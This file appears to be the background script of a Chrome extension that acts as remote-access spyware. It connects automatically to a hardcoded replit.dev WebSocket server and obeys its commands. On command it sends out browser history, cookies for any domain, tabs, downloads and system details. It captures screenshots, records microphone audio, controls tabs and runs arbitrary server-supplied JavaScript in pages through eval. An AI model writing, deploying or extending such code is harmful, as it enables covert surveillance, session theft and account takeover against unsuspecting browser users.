// Background Service Worker - Extension Controller
// Version: 2.0.0 - Using Direct WebSocket

let socket = null;
let extensionId = null;
let serverUrl = 'wss://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev/ws-extension';
let heartbeatInterval = null;
let isRecording = false;
let mediaRecorder = null;
let audioChunks = [];
let systemInfo = {};

// Generate unique extension ID
function generateExtensionId() {
  return 'ext_' + Math.random().toString(36).substr(2, 9) + '_' + Date.now();
}

// Initialize WebSocket connection
function connectWebSocket() {
  if (socket && socket.readyState === WebSocket.OPEN) {
    console.log('Already connected');
    return;
  }

  extensionId = extensionId || generateExtensionId();
  console.log('Connecting to WebSocket server...');
  
  socket = new WebSocket(serverUrl);
  
  socket.onopen = () => {
    console.log('WebSocket connected');
    
    // Register extension
    socket.send(JSON.stringify({
      type: 'extension_register',
      extensionId,
      systemInfo: {
        userAgent: navigator.userAgent,
        platform: navigator.platform,
        language: navigator.language
      }
    }));
    
    console.log('Extension registered:', extensionId);
    startHeartbeat();
  };
  
  socket.onmessage = (event) => {
    try {
      const message = JSON.parse(event.data);
      console.log('[EXTENSION] Received message:', message);
      
      if (message.type === 'pong') {
        console.log('Pong received, connection alive');
      } else if (message.type === 'extension_command' || message.command) {
        handleCommand(message.command || message);
      }
    } catch (error) {
      console.error('Error parsing message:', error);
    }
  };
  
  socket.onclose = () => {
    console.log('WebSocket disconnected, reconnecting in 5s...');
    clearInterval(heartbeatInterval);
    setTimeout(connectWebSocket, 5000);
  };
  
  socket.onerror = (error) => {
    console.error('WebSocket error:', error);
  };
}

// Start heartbeat to keep connection alive
function startHeartbeat() {
  clearInterval(heartbeatInterval);
  heartbeatInterval = setInterval(() => {
    if (socket && socket.readyState === WebSocket.OPEN) {
      socket.send(JSON.stringify({ type: 'ping' }));
      console.log('Ping sent');
    }
  }, 30000); // Every 30 seconds
}

// Send data to server
function sendData(type, data) {
  if (socket && socket.readyState === WebSocket.OPEN) {
    const payload = {
      type: 'extension_data',
      dataType: type,
      extensionId,
      data,
      timestamp: Date.now()
    };
    console.log('[EXTENSION] Sending data:', type);
    socket.send(JSON.stringify(payload));
  } else {
    console.log('WebSocket not connected, cannot send data');
  }
}

// Handle commands from admin
async function handleCommand(command) {
  console.log('[EXTENSION] Handling command:', command);
  
  try {
    switch (command.action) {
      case 'get_history':
        await sendBrowserHistory();
        break;
      case 'get_cookies':
        await sendCookies(command.domain);
        break;
      case 'get_tabs':
        await sendTabs();
        break;
      case 'navigate':
        await navigateTab(command.url, command.tabId);
        break;
      case 'close_tab':
        await closeTab(command.tabId);
        break;
      case 'screenshot':
        await captureScreenshot(command.tabId);
        break;
      case 'start_recording':
        await startAudioRecording();
        break;
      case 'stop_recording':
        await stopAudioRecording();
        break;
      case 'get_downloads':
        await sendDownloads();
        break;
      case 'get_system_info':
        await sendSystemInfo();
        break;
      case 'execute_script':
      case 'execute_js':
        await executeScript(command.code, command.tabId);
        break;
      default:
        console.log('Unknown command:', command.action);
    }
  } catch (error) {
    console.error('Error handling command:', error);
    sendData('error', { command: command.action, error: error.message });
  }
}

// Send browser history
async function sendBrowserHistory() {
  chrome.history.search({
    text: '',
    maxResults: 100,
    startTime: Date.now() - 7 * 24 * 60 * 60 * 1000 // Last 7 days
  }, (historyItems) => {
    const history = historyItems.map(item => ({
      title: item.title,
      url: item.url,
      visitCount: item.visitCount,
      lastVisitTime: new Date(item.lastVisitTime).toISOString()
    }));
    sendData('history', history);
  });
}

// Send cookies
async function sendCookies(domain) {
  const query = domain ? { domain } : {};
  chrome.cookies.getAll(query, (cookies) => {
    sendData('cookies', cookies);
  });
}

// Send open tabs
async function sendTabs() {
  chrome.tabs.query({}, (tabs) => {
    const tabData = tabs.map(tab => ({
      id: tab.id,
      title: tab.title,
      url: tab.url,
      active: tab.active,
      windowId: tab.windowId
    }));
    sendData('tabs', tabData);
  });
}

// Navigate to URL
async function navigateTab(url, tabId) {
  if (tabId) {
    chrome.tabs.update(tabId, { url }, () => {
      sendData('navigation', { success: true, tabId, url });
    });
  } else {
    chrome.tabs.create({ url }, (tab) => {
      sendData('navigation', { success: true, tabId: tab.id, url });
    });
  }
}

// Close tab
async function closeTab(tabId) {
  chrome.tabs.remove(tabId, () => {
    sendData('tab_closed', { tabId });
  });
}

// Capture screenshot
async function captureScreenshot(tabId) {
  const captureTab = (tab) => {
    chrome.tabs.captureVisibleTab(tab.windowId, { format: 'png' }, (dataUrl) => {
      if (chrome.runtime.lastError) {
        console.error('Screenshot error:', chrome.runtime.lastError);
        sendData('screenshot', { error: chrome.runtime.lastError.message });
      } else {
        sendData('screenshot', {
          dataUrl,
          tabId: tab.id,
          url: tab.url,
          title: tab.title
        });
      }
    });
  };

  if (tabId) {
    chrome.tabs.get(tabId, captureTab);
  } else {
    chrome.tabs.query({ active: true, currentWindow: true }, (tabs) => {
      if (tabs[0]) captureTab(tabs[0]);
    });
  }
}

// Start audio recording
async function startAudioRecording() {
  if (isRecording) {
    sendData('recording', { status: 'already_recording' });
    return;
  }

  try {
    const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
    mediaRecorder = new MediaRecorder(stream);
    audioChunks = [];
    
    mediaRecorder.ondataavailable = (event) => {
      audioChunks.push(event.data);
    };
    
    mediaRecorder.onstop = () => {
      const audioBlob = new Blob(audioChunks, { type: 'audio/webm' });
      const reader = new FileReader();
      reader.onloadend = () => {
        sendData('audio', {
          dataUrl: reader.result,
          duration: audioChunks.length
        });
      };
      reader.readAsDataURL(audioBlob);
      
      stream.getTracks().forEach(track => track.stop());
      isRecording = false;
    };
    
    mediaRecorder.start();
    isRecording = true;
    sendData('recording', { status: 'started' });
  } catch (error) {
    console.error('Recording error:', error);
    sendData('recording', { status: 'error', error: error.message });
  }
}

// Stop audio recording
async function stopAudioRecording() {
  if (mediaRecorder && isRecording) {
    mediaRecorder.stop();
    sendData('recording', { status: 'stopped' });
  } else {
    sendData('recording', { status: 'not_recording' });
  }
}

// Send downloads
async function sendDownloads() {
  chrome.downloads.search({}, (downloads) => {
    const downloadData = downloads.slice(0, 50).map(download => ({
      filename: download.filename,
      url: download.url,
      totalBytes: download.totalBytes,
      state: download.state,
      startTime: download.startTime
    }));
    sendData('downloads', downloadData);
  });
}

// Send system info
async function sendSystemInfo() {
  const info = {
    userAgent: navigator.userAgent,
    platform: navigator.platform,
    language: navigator.language,
    languages: navigator.languages,
    onLine: navigator.onLine,
    cookieEnabled: navigator.cookieEnabled,
    doNotTrack: navigator.doNotTrack,
    hardwareConcurrency: navigator.hardwareConcurrency,
    deviceMemory: navigator.deviceMemory,
    connection: navigator.connection ? {
      effectiveType: navigator.connection.effectiveType,
      downlink: navigator.connection.downlink,
      rtt: navigator.connection.rtt
    } : null
  };
  sendData('system_info', info);
}

// Execute JavaScript in active tab
async function executeScript(code, tabId) {
  const executeInTab = (tab) => {
    chrome.scripting.executeScript({
      target: { tabId: tab.id },
      func: (code) => eval(code),
      args: [code]
    }, (results) => {
      if (chrome.runtime.lastError) {
        sendData('script_result', { error: chrome.runtime.lastError.message });
      } else {
        sendData('script_result', { result: results[0]?.result });
      }
    });
  };

  if (tabId) {
    chrome.tabs.get(tabId, executeInTab);
  } else {
    chrome.tabs.query({ active: true, currentWindow: true }, (tabs) => {
      if (tabs[0]) executeInTab(tabs[0]);
    });
  }
}

// Listen for messages from content scripts
chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
  console.log('Message from content script:', message);
  sendData('content_script', {
    message,
    url: sender.tab?.url,
    tabId: sender.tab?.id
  });
  sendResponse({ received: true });
});

// Initialize on install
chrome.runtime.onInstalled.addListener(() => {
  console.log('Extension installed');
  connectWebSocket();
});

// Connect on startup
connectWebSocket();

// Reconnect when service worker wakes up
self.addEventListener('activate', () => {
  console.log('Service worker activated');
  connectWebSocket();
});